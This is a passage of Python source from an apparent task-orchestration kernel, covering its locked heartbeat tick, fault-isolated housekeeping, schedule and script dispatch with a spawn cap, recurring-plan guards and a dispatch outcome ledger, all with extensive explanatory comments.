            # A REFUSAL IS A REFUSAL, not a silence. `None` reads as "the dispatch did not
            # happen", which is the same as "the dispatch found nothing" -- and neither of
            # them is what happened.
            why = self._refusal_reason(emp, employee_id, stage)
            # NAME THE RIGHT CAUSE -- in one helper, so the rule is testable without arranging a
            # whole tick. See `_refusal_sentence`.
            why = self._refusal_sentence(emp, employee_id, stage, why)
            self.record_dispatch(dispatch_id, "refused", why)
            return {"stage": stage, "dispatched": False, "why": why}
        # The outcome is recorded BEFORE the body runs: a dispatch that dies inside the harness
        # still has a row saying it claimed work, so the doctor can tell "it never started" from
        # "it started and the body took it down".
        self.record_dispatch(dispatch_id, "dispatched", None, claimed.run["id"])
        return self.run_driver(claimed, emp["driver"])

    def tick(self, foreground: bool = False) -> dict:
        """Idempotent heartbeat; call it from any timer (systemd, cron, a harness scheduler).

        Serialized across processes. CONTRACT.md §5 names two invokers (the systemd timer and a
        gateway's clock organ) and the liveness stamp is explicitly best-effort, so
        two overlapping ticks could both sweep leases and fire schedules — duplicate side
        effects on a live instance, exactly what the single-writer rule exists to prevent. A
        tick that finds the lock held returns `{"busy": True}` without raising: the next timer
        fires in two minutes and a skipped tick is normal, not an error. A home that cannot
        create the lock file (read-only) still ticks — best-effort by contract, like the
        stamp itself.
        """
        import fcntl
        lock_path = self.home.root / ".tick.lock"
        try:
            lock_fd = os.open(lock_path, os.O_RDWR | os.O_CREAT, 0o600)
        except OSError:
            lock_fd = None
        if lock_fd is not None:
            try:
                fcntl.flock(lock_fd, fcntl.LOCK_EX | fcntl.LOCK_NB)
            except OSError:
                os.close(lock_fd)
                return {"busy": True, "swept": [], "orphaned": 0, "triggered": 0, "fired": [],
                        "notified": 0, "delivered": 0, "salvaged": 0, "trigger_failures": []}
        try:
            return self._tick_locked(foreground)
        finally:
            if lock_fd is not None:
                try:
                    fcntl.flock(lock_fd, fcntl.LOCK_UN)
                except OSError:
                    pass
                os.close(lock_fd)

    def _tick_locked(self, foreground: bool = False) -> dict:
        # The body, under the lock. `_tick_locked` exists so `tick` reads as one policy (lock,
        # run, release) and the heartbeat's work stays a plain method the tests call directly.
        salvaged = self._salvage()
        # The adopted estate, observed on the same heartbeat that observes everything else. It had no
        # automatic caller at all — `reconcile` was a manual command — so every adopted row went stale
        # an hour after anyone last ran it and the doctor's `automation.unseen` fired on every tick.
        # Best-effort by contract: a probe that cannot run must not take the heartbeat with it.
        try:
            from holon.execution import automations
            automations.reconcile_if_due(self)
        except Exception:
            pass
        # THE QUALITY DOSSIER, ON THE SAME HEARTBEAT -- the third mechanism this session found with
        # no automatic caller. `dossier.build` is tested, `Lifecycle.set_dossier` is written, and the
        # only caller was `holon lifecycle dossier`, once per automation, by hand. Measured live
        # 2026-11-23: **0 of 125 automations had one.** Objective 2's whole point is that the
        # load-bearing parts of a dossier are what the automation actually WROTE, measured rather
        # than declared -- and a dossier nobody generates measures nothing.
        #
        # Bounded: a few per tick, so a 125-row estate is covered over minutes rather than in one
        # long stall, and `last_tick`'s liveness stamp is never the thing that pays for it.
        try:
            # `refresh_probed=True`: the sweep visits attached-but-UNPROVED rows as well, so a
            # dossier that could not be proved when it was attached is re-read once the automation's
            # own runs have supplied the evidence. Measured live 2026-11-23: 125 dossiers, 0 proved,
            # 0 in production -- the gate was right and the estate was stuck, because the only
            # producer of `probed=1` was a CLI command nothing calls. A flag written once and never
            # revisited is a fact that decays in place.
            self._sweep_dossiers(limit=int(self.config["healing"].get("dossier_per_tick") or 2),
                                 refresh_probed=True)
        except Exception:
            pass
        # THE FAILURE-CLASS SWEEP, ON THE SAME HEARTBEAT. `classify_failures` fills the class on
        # runs that ended before the rule existed, and it had NO CALLER ANYWHERE outside its tests
        # -- so 336 runs on the live estate stayed in the unexplained bucket, the window reported
        # them as silent failures, and the fix was already written and tested and never ran.
        # This is `reconcile_if_due`'s precedent exactly: a documented mechanism with no reader.
        #
        # Best-effort by contract: a sweep that cannot finish must not take the heartbeat with it.
        #
        # AND A CADENCE, NOT A PER-TICK RUN. The sweep reads every candidate run's log -- a file
        # read inside the write transaction -- so its cost is the candidate population, and that
        # population is a function of the classifier's COVERAGE rather than of the estate's size:
        # measured 2026-11-25, 24 candidates on an instance with 969 failures, because 977 of 1,001
        # runs are already named. Should coverage regress, the population grows with it, and a
        # 600-candidate scratch instance measured 19.2 s of identical work with the write lock held
        # -- which starves every CLI invocation that needs the same file. The `evidence` term keeps
        # the fixed point from re-reading settled rows, but nothing bounds the UNSETTLED ones, so
        # the cadence is what does. 30 minutes matches `doctor_every_min` and `lint_every_min`, and
        # 0 = off (the ledger stays readable with `holon run show`).
        every = int(self.config["cadence"].get("failure_sweep_every_min", 30) or 0)
        last = self._setting("failure_sweep_ts")
        if every and not (last and last > (datetime.now(timezone.utc)
                                           - timedelta(minutes=every)).strftime(
                                               "%Y-%m-%dT%H:%M:%S.%fZ")):
            with write_txn(self.wconn):
                self.wconn.execute("INSERT OR REPLACE INTO settings VALUES ('failure_sweep_ts', ?)",
                                   (now(),))
            # Best-effort by contract: a sweep that cannot finish must not take the heartbeat with it.
            try:
                self.work.classify_failures()
            except Exception:
                pass
        # THE DREAM PASS, ON THE SAME HEARTBEAT -- the fourth mechanism this session found with no
        # automatic caller. `[dream] enabled` was documented as "the only key that decides whether
        # the LOOP runs it at all", and no loop ran it: `Dream.run` was reachable only from
        # `holon dream run`, by hand. The leased engine, the lease-reclaim sweep and the mutation
        # gates were all built, tested and never fired on their own.
        #
        # Off by default, and the default holds: a pass that wrote to memory unattended is exactly
        # what `auto_commit` exists to gate, and the heartbeat imports the working tree. `reclaim_stale`
        # runs whenever the dream is enabled at all, because a lease nobody clears is a row stuck in
        # `running` forever whether or not the pass is on.
        dream_report = None
        try:
            dream_report = self._dream_if_due()
        except Exception:
            pass
        # N-1: THE PRE-CHAIN HOUSEKEEPING IS FAULT-ISOLATED, like the `triggers()` chain below.
        # `sweep_leases`, `breaker.revert_stale_probes` and `sweep_orphans` run BEFORE the chain,
        # and until 2026-11-23 they were unguarded: a single raising row -- measured live, a stale
        # `automation_gates` CHECK that made `revert_stale_probes` raise `IntegrityError` -- aborted
        # the WHOLE tick. Lease reclamation, dispatch, due-schedule firing, retros, the backup and
        # the liveness stamp all stopped for two days, and `holon-tick.service` crash-looped. The
        # steps the chain never reached took the engine down with them. Each housekeeping step now
        # gets the chain's own boundary: contained, recorded in `degraded` (never a silent `pass`,
        # which is the dead-letter self-heal Hydrogen's audit named), and opened as an incident --
        # but the tick still sweeps, dispatches, fires schedules, and stamps liveness.
        degraded: list[dict] = []

        def _housekeep(name: str, fn):
            try:
                return fn()
            except Exception as e:  # one bad housekeeping step must not end the heartbeat
                degraded.append({"step": name, "error": f"{type(e).__name__}: {e}"})
                try:
                    self._incident(f"Incident: the {name} housekeeping step failed",
                                   f"`{name}` raised {type(e).__name__}: {e}\n\nEvery later step in "
                                   f"the tick still ran -- the heartbeat is fault-isolated -- but this "
                                   f"one did nothing this tick. The traceback is in the journal for the "
                                   f"heartbeat unit.")
                except Exception:               # an incident path that fails is not worth dying for
                    pass
                return None

        swept = _housekeep("sweep_leases", self.work.sweep_leases) or []
        # The routine right after the one that ends runs: a reservation whose run is
        # gone is the same kind of orphan, and the same sweep window is the right one.
        _housekeep("budget_reconcile", self._reconcile_budget_orphans)
        _housekeep("worktree_cleanup", self._cleanup_stale_worktrees)
        # A PROBE THAT NEVER RAN MUST GO BACK TO `gated`, or a release silently becomes a free pass:
        # `release` moves a subject to `probing` so it gets ONE run, and if that run never happens
        # the subject would sit ungated forever. The heartbeat is the only thing that runs often
        # enough to notice.
        if self.work.breaker is not None:
            _housekeep("revert_stale_probes", self.work.breaker.revert_stale_probes)
        # BEFORE anything claims: a stage whose work is already closed can never land, and a
        # board that offers it wastes a dispatch and a body's run. Measured live 2026-11-14:
        # 883 of 2,106 ready stages were orphaned this way.
        orphaned = _housekeep("sweep_orphans", self.work.sweep_orphans) or []
        # IG-3: CLOSE THE DISPATCHES THAT DIED BEFORE THEY CLAIMED. A child killed on the way to
        # `claim` (OOM, SIGKILL, a crash in the interpreter) leaves a `finished_at IS NULL` row
        # forever; the reaper closes each as `crashed` through the same path a death-report uses, so
        # the dead count stops growing and the breaker sees it. Fault-isolated like every housekeeping
        # step: a reap that raises is named in `degraded`, never takes the tick with it.
        _housekeep("reap_dead_dispatches", self._reap_dead_dispatches)
        triggered = self.triggers(swept)
        notified = self.notify()
        delivered = self._deliver()
        fired = []
        # Read ONCE, here, so both the schedule loop and the script sweep below honour the same
        # number. Recomputing it per loop is how a bound came to apply to one lane and not the
        # other -- and a bound that binds one lane is a bound an operator cannot reason about.
        spawn_cap = self.script_spawn_cap()
        spawned = 0
        for s in self.schedules.take_due():
            # THE SPAWN CEILING IS READ ONCE, FROM THE SHARED READER. A bound the tick recomputes
            # is a bound that can disagree with what the reader reports -- and the first version of
            # this feature had exactly that: a tested `script_spawn_cap()` the tick ignored, so the
            # cap was 8 on paper and unbounded in fact.
            retired_refs = set(self._retired_automations())
            # A RETIRED OR PROPOSED AUTOMATION DOES NOT FIRE, and the tick SAYS so. `retired` is
            # the state whose only behaviour is not running; a `proposed` one is declared and
            # untested, waiting on the Chair's flip. Silently skipping either reads as "nothing was
            # due", which is the same silence the rest of this record exists to remove.
            if s["id"] in retired_refs:
                # NAME THE STATE rather than guessing. "Retired" and "proposed" are different
                # facts with different remedies -- one is withdrawn, the other is waiting on the
                # Chair's flip -- and a report that calls both "retired" sends an operator looking
                # for a withdrawal that never happened.
                st = "retired"
                for kind in vocab.AUTOMATION_KINDS:
                    try:
                        got = self.lifecycle.state_of(kind, s["id"])
                    except Exception:
                        got = None
                    if got:
                        st = got
                        break
                fired.append({"schedule": s["id"], st: True})
                self.schedules.record_outcome(s["id"], True)
                continue
            # A GATED SCHEDULE DOES NOT FIRE. The breaker stops a subject by subject; a schedule
            # whose operation is gated must not be dispatched again on the next tick.
            if self.schedule_gated(s["id"]):
                fired.append({"schedule": s["id"], "gated": True})
                self.schedules.record_outcome(s["id"], True)
                continue
            if s["kind"] == "recurring":
                # THE RECURRING BRANCH IS GUARDED LIKE THE WAKE BRANCH, and it was the only one
                # that was not. `_fire_recurring` resolves a plan and its parent work through
                # `work.get`, which raises `NotFound` on a missing row — so one malformed schedule
                # row aborted `tick()` for EVERY later schedule, and `take_due` had already
                # advanced their `next_run_at` in its own transaction, so those windows were gone
                # with no row saying so. Measured while red-teaming this design: the wake branch
                # has had this guard since the dispatch ledger, and the branch above it never did.
                if spawn_cap and spawned >= spawn_cap:
                    # The window stays DUE: `take_due` advanced it, and a cap that consumed the
                    # window would silently drop the firing rather than defer it.
                    fired.append({"schedule": s["id"], "deferred": "script spawn cap"})
                    continue
                try:
                    out = self._fire_recurring(s)
                    spawned += 1
                    fired.append(out)
                except Exception as e:  # one bad row must not end the organization's heartbeat
                    self.schedules.record_outcome(s["id"], False)
                    fired.append({"schedule": s["id"], "error": str(e)})
                continue
            if foreground:
                # A WAKE WHOSE EMPLOYEE CANNOT CLAIM IS SKIPPED, NOT CRASHED INTO. The wake path
                # called `dispatch` with no check at all, and `claim` raises `TransitionError` for
                # an employee who cannot claim -- so every wake for a paused or retired employee
                # ended as a CRASHED dispatch. MEASURED LIVE 2026-11-24: **27 enabled schedules**
                # pointed at employees who could not claim, two of them on a 15-minute cron, so the
                # estate was manufacturing a crash every fifteen minutes and `dispatch.crashed` was
                # an error on the doctor's board.
                #
                # AND THE CHECK ASKS THE CLAIM RATHER THAN RESTATING IT. The first version wrote
                # `status != 'active'` here, which is a SECOND list of who may claim: `claimant` --
                # the one gate that raises -- has accepted `('active','probation')` since P1.5, so
                # the arm skipped 25 probation employees whose wakes would have run. A probation head
                # is an ELIGIBLE APPROVER (`resolve_approver` admits probation) whose approvals could
                # therefore never be dispatched: the row was minted to a body the wake would not
                # wake, with no message and no reminder. Hydrogen's round-4 review named it the
                # probation split-brain. The 25 were also misdiagnosed: `Kernel.claim` raises "has
                # no role that performs the '<stage>' stage" for a role mismatch, which is a
                # different `TransitionError` than a status refusal.
                try:
                    self.claimant(s["employee_id"])
                    _cannot = None
                except TransitionError as e:
                    _cannot = str(e)
                if _cannot is not None:
                    _did = self.begin_dispatch(None, s["employee_id"], s["stage"])
                    self.record_dispatch(
                        _did, "refused",
                        f"{_cannot}; this employee cannot claim work, so the wake "
                        f"was skipped (set them active, or disable the schedule)")
                    # AND THE SKIP IS RECORDED WHERE `schedule.skipping` CAN SEE IT. A refusal row
                    # in `dispatches` is a fact about one firing; the doctor's rule counts `skipped:`
                    # EVENTS on the schedule. Without this line a wake refused every fifteen minutes
                    # for days is invisible to the one check that exists to notice -- measured
                    # 2026-11-24, 73 schedules refused 108 times each in 24 hours while the estate
                    # recorded 27 skipped events in total, and the doctor reported 5 rows.
                    self.work._event("schedule", s["id"], None, None,
                                     f"skipped: the wake for employee {s['employee_id']} was "
                                     f"refused ({_cannot})",
                                     actor="kernel")
                    self.schedules.record_outcome(s["id"], True)
                    fired.append({"schedule": s["id"], "skipped": _cannot})
                    continue
                try:
                    res = self.dispatch(s["employee_id"], s["stage"])
                    # A REFUSAL IS NOT A DISPATCH, and the two are not the same kind of thing.
                    #
                    # The SCHEDULE'S outcome stays a success: the wake ran, and the dispatch
                    # answered. A refusal is a normal answer -- over its ceiling, backing off,
                    # smoke-blocked, at its concurrency cap -- and `failure_streak` is what
                    # opens an incident ("schedule X keeps failing"), so charging a budget
                    # pause to it would open an incident against a wake that did nothing
                    # wrong. A schedule that really failed is the CLI's except path, which
                    # records the failure.
                    self.schedules.record_outcome(s["id"], True)
                    # The TICK'S REPORT reads the field the dispatch set, not the shape of the
                    # return value: `bool(res)` read a refusal -- a dict, and a dict is
                    # truthy -- as "the dispatch happened", so the heartbeat's own record of
                    # what it did counted every refusal as work.
                    #
                    # The ABSENCE of the marker means a dispatch: a refusal says
                    # `dispatched: False` explicitly, and a dispatch returns the run's own
                    # dict, which has no such field. So the default is True.
                    out = {"schedule": s["id"], "dispatched": bool((res or {}).get("dispatched", True))}
                    if not out["dispatched"]:
                        out["why"] = (res or {}).get("why")
                        # Same reason as the inactive-employee branch: a refusal the doctor cannot
                        # see is a stall the board reports as healthy. MEASURED 2026-11-24: the
                        # breaker alone accounted for 4811 of 6960 refusals in 24 hours, spread over
                        # 73 schedules at exactly 108 firings each -- every fifteen minutes, all day
                        # -- and not one of them reached `schedule.skipping`, because that rule
                        # counts `skipped:` events and only the clock-gap path wrote them.
                        self.work._event("schedule", s["id"], None, None,
                                         f"skipped: {(res or {}).get('why') or 'the dispatch was refused'}",
                                         actor="kernel")
                    fired.append(out)
                except Exception as e:  # one failing employee must not stop the organization's heartbeat
                    self.schedules.record_outcome(s["id"], False)
                    fired.append({"schedule": s["id"], "error": str(e)})
            else:
                self._spawn_dispatch(s["employee_id"], s["stage"], s["id"])
                fired.append({"schedule": s["id"], "spawned": True})
        for wid in self.held_checks():  # results an agent handed in itself, whose dispatcher did not finish them
            if foreground:
                fired.append({"post_execute": wid, **{k: v for k, v in self.post_execute(wid).items() if k != "work"}})
            else:
                self._spawn([sys.executable, "-m", "holon", "--home", str(self.home.root), "post-execute", wid])
                fired.append({"post_execute": wid, "spawned": True})
        # THE SCRIPT SWEEP HONOURS THE SPAWN BOUND, and the bound counts SCRIPT STAGES. This is
        # the sweep that spends them -- the recurring branch above can only reach a script stage
        # through a plan, and an instance that declares the bound must have it enforced where the
        # spawning actually happens.
        deferred_scripts = []
        for (sid,) in self.wconn.execute("SELECT id FROM tasks WHERE status='ready' AND stage='execute' AND "
                                         "lane='script' ORDER BY priority, created_at").fetchall():
            if sid in self.backed_off():
                continue
            if spawn_cap and spawned >= spawn_cap:
                # The stage stays READY: it is deferred, not consumed. A cap that ran the stage
                # out of existence would silently drop work rather than hold it for the next tick.
                deferred_scripts.append(sid)
                continue
            if foreground:
                res = self.run_script(sid)
                # COUNT WHAT WAS CLAIMED, NOT WHAT WAS OFFERED. `run_script` returns None when the
                # department ceiling refuses the claim -- and incrementing on a refusal let the
                # bound run past its own number while reporting every refused stage as work.
                if res is None:
                    fired.append({"script": sid, "claimed": False})
                    continue
                spawned += 1
                fired.append({"script": sid, "work": (res or {}).get("work", {}).get("status")})
            else:
                self._spawn([sys.executable, "-m", "holon", "--home", str(self.home.root), "run-script", sid])
                spawned += 1
                fired.append({"script": sid, "spawned": True})
        # The heartbeat's liveness stamp: the last successful tick's unix seconds, at
        # .clock/last_tick — the file the gateway's clock organ and the kernel's own
        # timer both write, and the doctor's heartbeat.stale check reads. Best-effort by
        # contract (organs.rs): a tick that cannot write it still did its work.
        try:
            clock_dir = self.home.root / ".clock"
            clock_dir.mkdir(exist_ok=True)
            (clock_dir / "last_tick").write_text(str(int(datetime.now(timezone.utc).timestamp())))
        except OSError:
            pass
        return {"swept": swept, "orphaned": len(orphaned), "triggered": triggered, "fired": fired, "notified": notified, "delivered": delivered,
                # N-1: WHAT THE TICK COULD NOT DO THIS PASS. A housekeeping step that raised is
                # contained and named here (and opened as an incident), so a degraded heartbeat is
                # visible rather than silent -- the dead-letter self-heal the audit named.
                "degraded": degraded,
                # A TICK THAT RAN OUT OF ROOM SAYS SO. Before, `fired` held only the ones it
                # reached and nothing said there were more -- a drained board and a full one read
                # the same, which is the silence this whole record is about.
                "script_deferred": len(deferred_scripts),
                "salvaged": salvaged,
                # WHETHER THE DREAM RAN, AND WHAT IT FOUND. The pass had no automatic caller, so
                # the tick is now the caller -- and a caller whose work is invisible is the silence
                # the loop kept being measured by. None when it is off or found nothing to do.
                "dream": dream_report,
                # how many feedback loops RAISED. The summary line said how many fired and never
                # whether any had stopped: a tick with every loop broken read the same as a clean one.
                "trigger_failures": list(getattr(self, "_trigger_failures", []))}

    def _salvage(self) -> list[str]:
        """A run whose lease expired but whose agent wrote its result (its dispatcher died after the harness
        finished): the result is handed in instead of counting the run as failed and doing the work again."""
        out = []
        for (rid,) in self.wconn.execute("SELECT id FROM runs WHERE status='running' AND lease_until<?",
                                         (now(),)).fetchall():
            try:
                if isolation.read_agent_file(self.home.run_dir(rid) / "result.json") is None:
                    continue
                self.submit(rid, defer=True)
            except (isolation.IsolationError, TransitionError, ValueError):
                continue
            with write_txn(self.wconn):
                self.work._event("run", rid, None, None, "salvaged: its result was on disk when its lease expired",
                                 actor="kernel")
            out.append(rid)
        return out

    def fire_routine(self, schedule_id: str, payload: str | None = None) -> dict:
        """H7: fire an event operation once per cooldown. The runtime that saw a matching event calls
        this (a gateway, a webhook receiver — `holon operation fire`); Holon never matches events
        itself. The payload rides on the firing's work as a message, where the executor's brief shows
        it. Cooldown first, then the same skip-if-open guard a cron firing has.

        THE COOLDOWN IS ONE TRANSACTION, NOT A CHECK AND A WRITE. It read `next_run_at`, decided the
        cooldown had passed, and then called `arm_cooldown`, which opens its OWN transaction --
        neither the read nor the arming UPDATE was guarded, and this path is not under `.tick.lock`
        (only `tick()` takes it). Two overlapping `holon operation fire` calls -- a webhook receiver
        plus a CLI invocation -- both passed the check and both fired, so one event opened two works.
        `take_due` already does this correctly inside `write_txn`; this path now matches it, and the
        schedule is RE-READ inside the transaction so the value tested is the value written against.
        """
        with write_txn(self.wconn):
            s = self.schedules.get(schedule_id)
            if not s["event"]:
                raise TransitionError(
                    f"schedule {schedule_id} has no event; a cron schedule fires on its clock")
            if not s["enabled"]:
                return {"schedule": schedule_id, "skipped": "disabled"}
            if s["next_run_at"] and s["next_run_at"] > now():
                return {"schedule": schedule_id, "skipped": f"cooldown until {s['next_run_at']}"}
            # the arming UPDATE is guarded on the value just tested, so the loser of a race writes
            # nothing and the winner's cooldown stands
            armed = self.schedules.arm_cooldown(
                schedule_id, int(self.config.get("events", {}).get("cooldown_s", 300)),
                expected_next_run_at=s["next_run_at"])
            if not armed:
                return {"schedule": schedule_id,
                        "skipped": "another firing armed the cooldown first"}
        out = self._fire_recurring(s)
        wid = out.get("recurring_work")
        if wid and payload:
            self.work.post_message("event", f"work:{wid}", f"{s['event']}\n{payload}", task_id=wid)
        return out

    def _command_resolves(self, cmd: str) -> bool:
        """Does this command resolve on this machine? The module-level rule, kept as a method
        because `_fire_recurring` and `run_script` both call it on the kernel."""
        return command_resolves(cmd)

    def _fire_recurring(self, s: dict) -> dict:
        """A fresh instance of the recurring plan, unless its work was cancelled (the schedule is turned off),
        its command no longer exists (same, with the reason), or the previous instance is still open (this
        firing is skipped, so slow work never piles up)."""
        plan = self.work.get(s["template_id"])
        source = self.work.get(plan["parent_id"])
        if source["status"] == "cancelled":
            self.schedules.set_enabled(s["id"], False)
            return {"schedule": s["id"], "disabled": f"its work {source['id']} was cancelled"}
        # THE PLAN ITSELF, NOT ONLY ITS PARENT. This checked `source['status']` and never the
        # plan's, so `holon task cancel <plan_id>` — cancelling the template while the operation's
        # work stayed open — left the schedule firing copies of a cancelled plan forever, with
        # every guard green. A cancelled template is the same fact as a cancelled work, one level
        # down, and it stops the schedule for the same reason.
        if plan["status"] == "cancelled":
            self.schedules.set_enabled(s["id"], False)
            return {"schedule": s["id"], "disabled": f"its plan {plan['id']} was cancelled"}
        # THE COMMAND MUST STILL EXIST. A schedule firing a command that is not there fails
        # on every tick and reports it as a run failure — which reads as "the work is
        # failing" when the truth is "the work is gone".
        #
        # AND THE APPROVAL MUST BE THERE — AND IT WAS NEVER ACTUALLY READ. This called
        # `approved_plan(s['template_id'])`, but `template_id` IS the plan task, and `approved_plan`
        # takes a WORK id (`stages(work_id, 'approve', 'done')`, then `needs(approve_id)` to reach the
        # plan). So it returned None on every call, `or {}` made `cmd` the empty string, and
        # `if cmd and ...` skipped the command gate — the pre-flight below was UNREACHABLE. The one
        # guard written to stop a dead command firing forever had never run.
        approved = self.work.approved_plan(source["id"])
        if approved is None:
            self.schedules.set_enabled(s["id"], False)
            return {"schedule": s["id"], "disabled": f"its work {source['id']} has no approved plan"}
        # ONE EXTRACTOR FOR BOTH PRE-FLIGHTS. Reading only `body.command` missed an operation
        # whose steps carried the command, so a schedule whose step named a program that no longer
        # exists ran, failed, and repeated on a clock -- which is the exact shape the pre-flight
        # exists to catch. `operation_commands` reads both shapes.
        body = (approved.get("output") or {}).get("body") or {}
        for cmd in operation_commands(body):
            if cmd and not self._command_resolves(cmd):
                self.schedules.set_enabled(s["id"], False)
                with write_txn(self.wconn):
                    self.work._event("schedule", s["id"], None, None,
                                     f"disabled: its command does not resolve on this machine "
                                     f"({cmd.split(' ')[0]}); a schedule that cannot run is not a schedule",
                                     actor="kernel")
                return {"schedule": s["id"],
                        "disabled": f"its command does not resolve: {cmd.split(' ')[0]}"}
        prev = self.wconn.execute(
            "SELECT id FROM tasks WHERE stage IS NULL AND requested_by=? AND status NOT IN "
            f"({','.join('?' * len(vocab.TERMINAL))})", (f"recurring:{plan['id']}", *vocab.TERMINAL)).fetchone()
        if prev:
            # AN OPEN INSTANCE THAT WILL NEVER FINISH IS NOT OVERLAP, IT IS A JAM. The guard below
            # exists so two firings do not run at once, and it had no escape: measured live
            # 2026-11-23, `recon-builtin` had skipped TWELVE windows because one instance from
            # 2026-11-16 was still `open` -- a week of a daily operation doing nothing, reported as
            # 14 `schedule.skipping` errors the doctor could name but nothing could clear.
            #
            # The bound scales with the schedule's own cadence, because that is the only clock that
            # knows what "still working" means: ten firing-intervals. A daily job gets ten days, an
            # hourly one ten hours. Past that the instance is abandoned, so it is closed with the
            # reason recorded (law 4: through `Work._set`, hash-chained) and the schedule fires.
            # Cancelling rather than deleting: the work and its evidence stay readable, and a
            # retro that later completes has a parent to attach to.
            cron = None
            try:
                cron = s["cron"]
            except (IndexError, KeyError):
                cron = None
            if self._recurring_instance_abandoned(prev[0], cron):
                try:
                    self.work._finish(self.work.get(prev[0]), "cancelled",
                                      "abandoned: open past ten of its schedule's own intervals, "
                                      "so the schedule could not fire again", actor="kernel")
                    self.work._event("schedule", s["id"], None, None,
                                     f"the previous instance {prev[0]} was open past ten of its own "
                                     "intervals and is cancelled; the schedule fires again",
                                     actor="kernel")
                    prev = None
                except Exception:
                    # A close that fails must not stop the firing it was meant to unblock; fall
                    # through to the ordinary skip and let the next tick try again.
                    prev = prev
            if prev:
                with write_txn(self.wconn):
                    self.work._event("schedule", s["id"], None, None, f"skipped: {prev[0]} from the last firing is open",
                                     actor="kernel")
                return {"schedule": s["id"], "skipped": prev[0]}
        return {"schedule": s["id"], "recurring_work": self.work.instantiate_recurring(s["template_id"])["id"]}

    # ── what happened to a dispatch ──────────────────────────────────────────────────────────
    #
    # A dispatch is the heartbeat's CHILD PROCESS. It is spawned, it does the claiming, it runs
    # the body, and it reports what happened. Until 2026-11-12 the report was a line in
    # `execution/runtime/dispatch.log` -- and that file had NO consumer. Measured that day: a
    # dispatch died 246 times in an hour with every guard green. The clock ticked, every schedule
    # still read live, the doctor was silent, the backup ran, and the only evidence was a
    # traceback in a log nothing read.
    #
    # So the outcome is a ROW. The tick writes the dispatch BEFORE it spawns the child, because
    # the child may die before it can write anything -- an OOM kill, a SIGKILL, a crash in the
    # interpreter itself. A dispatch that started and never reported is detectable: it has no
    # outcome, and its run is not alive.

    def begin_dispatch(self, schedule_id: str | None, employee_id: str | None,
                       stage: str | None) -> str:
        """Record a dispatch the moment it is decided, before anything is spawned.

        Best-effort by contract: a ledger that cannot be written must not stop the heartbeat
        from doing its work. A dispatch with no row is a dispatch the doctor cannot see, so the
        failure is worth a line in the dispatch log -- but the heartbeat goes on.
        """
        did = new_id("dispatch")
        try:
            with write_txn(self.wconn):
                self.wconn.execute(
                    "INSERT INTO dispatches (id, schedule_id, employee_id, stage, spawned_at) VALUES (?,?,?,?,?)",
                    (did, schedule_id, employee_id, stage, now()))
        except sqlite3.Error as e:
            # **NOT THE DISPATCH LOG.** The audit's finding 4 was "the one file where all of it
            # is written has no consumer", and the fix moved the ledger's successes into a
            # table. The FAILURE path was left writing to that same dead file -- so the one
            # case where the ledger lost a row was the one case nobody could see. A dispatch
            # with no row is a dispatch the doctor's `dispatch.dead` check cannot find, and a
            # check that cannot see it cannot report it.
            #
            # So the failure goes to the audit trail, which HAS a consumer (`holon events`,
            # `holon audit walk`, the chain verifier): the ledger is the hash-chained record
            # of what the organisation did, and a row it could not write belongs in it.
            self._dispatch_log(f"could not record the dispatch {did}: {e}")
            try:
                self.work._event("dispatch", did, None, "unrecorded",
                                 f"the dispatch ledger could not record this dispatch: {e}")
            except Exception:
                pass   # the trail is down too; the line in the dispatch log is all that is left
        return did

    def record_dispatch(self, dispatch_id: str | None, outcome: str, why: str | None = None,
                        run_id: str | None = None) -> dict | None:
        """Say how a dispatch ended. One writer per outcome, and the vocabulary is closed.

        `outcome` is checked against `vocab.DISPATCH_OUTCOMES` because a row that says something
        else is a row no reader can interpret: the doctor's checks group by outcome, and an
        unknown word would fall out of every group and read as "no outcome at all".

        RETURNS `{"recorded": True}` when this call closed the row, and
        `{"recorded": False, "existing": <outcome>, "at": <finished_at>}` when somebody else had
        already closed it. `None` means the call could not be made at all (no id, or a database
        error). A caller that cannot tell the first two apart cannot log the race, and a silent
        no-op is how the second writer's story stays invisible.

        THE UPDATE CARRIES `AND finished_at IS NULL` RATHER THAN THE CALLER FILTERING. The reaper
        selects open rows and then calls this on each; a child reporting between the two would have
        its own outcome replaced by `crashed`, and the breaker is then raised on the schedule
        subject, so a schedule that just succeeded is gated with only the Chair's `release()` as an
        exit. Putting the guard here means every caller inherits it — the loser of any race is the
        second writer, whatever it is — where a guard in the reaper alone would leave the child's
        own death-report and the command surface free to overwrite.
        """
        if outcome not in vocab.DISPATCH_OUTCOMES:
            raise ValueError(f"unknown dispatch outcome {outcome!r}; "
                             f"it must be one of {vocab.DISPATCH_OUTCOMES}")
        if not dispatch_id:
            return None
        try:
            with write_txn(self.wconn):
                # `outcome = 'dispatched'` IS A REFINEMENT, NOT A FINISHED ROW. `_dispatch`
                # records `dispatched` BEFORE it runs the body, so a harness that then dies must be
                # able to refine that row to `crashed` -- the crash handler is the second writer by
                # design. What must not happen is a second writer replacing a row that already
                # carries a CONCLUSION (`refused`, `spawn_failed`, or a reaper's `crashed`), which
                # is the race this guard exists for.
                cur = self.wconn.execute(
                    "UPDATE dispatches SET finished_at=?, outcome=?, why=?, "
                    "run_id=COALESCE(?, run_id) WHERE id=? "
                    "AND (finished_at IS NULL OR outcome = 'dispatched')",
                    (now(), outcome, (why or None) and why[:500], run_id, dispatch_id))
                if not cur.rowcount:
                    # SOMEBODY ELSE ALREADY CLOSED THIS ROW. The reaper selects
                    # `finished_at IS NULL` and then calls this on each, and a child that reports
                    # its own outcome between the two has that outcome replaced by `crashed` -- and
                    # the breaker is raised on the schedule subject, so a schedule that just
                    # succeeded is gated with only the Chair's release() as an exit. The guard
                    # belongs in the WRITER because every caller then inherits it: the loser of any
                    # race is the second writer, whatever it is.
                    row = self.wconn.execute("SELECT outcome, finished_at FROM dispatches WHERE id=?",
                                              (dispatch_id,)).fetchone()
                    return {"recorded": False, "existing": row["outcome"] if row else None,
                            "at": row["finished_at"] if row else None}
        except sqlite3.Error:
            return None
        # TELL THE BREAKER HOW THE DISPATCH ENDED. A dispatch that crashed is a failure with a
        # SUBJECT -- the schedule that fired it -- and without this the class-aware breaker saw
        # only run-level failures, so a schedule whose every dispatch crashed was retried at
        # every wake while `failure_streak` recorded nothing anyone read.
        try:
            if outcome in ("crashed", "failed") and self.work.breaker is not None:
                from holon.execution import breaker as _bk
                why_text = why or ""
                task_id = self._dispatch_subject(dispatch_id)
                cls = self._classify_failure_text(why_text)
                # THE SCHEDULE THE ROW NAMES IS A SUBJECT IN ITS OWN RIGHT. A wake that dispatches
                # into a crash is that SCHEDULE's failure, and a schedule asks "am I gated?"
                # through `schedule:<id>` -- so keying only the task's subject left the schedule
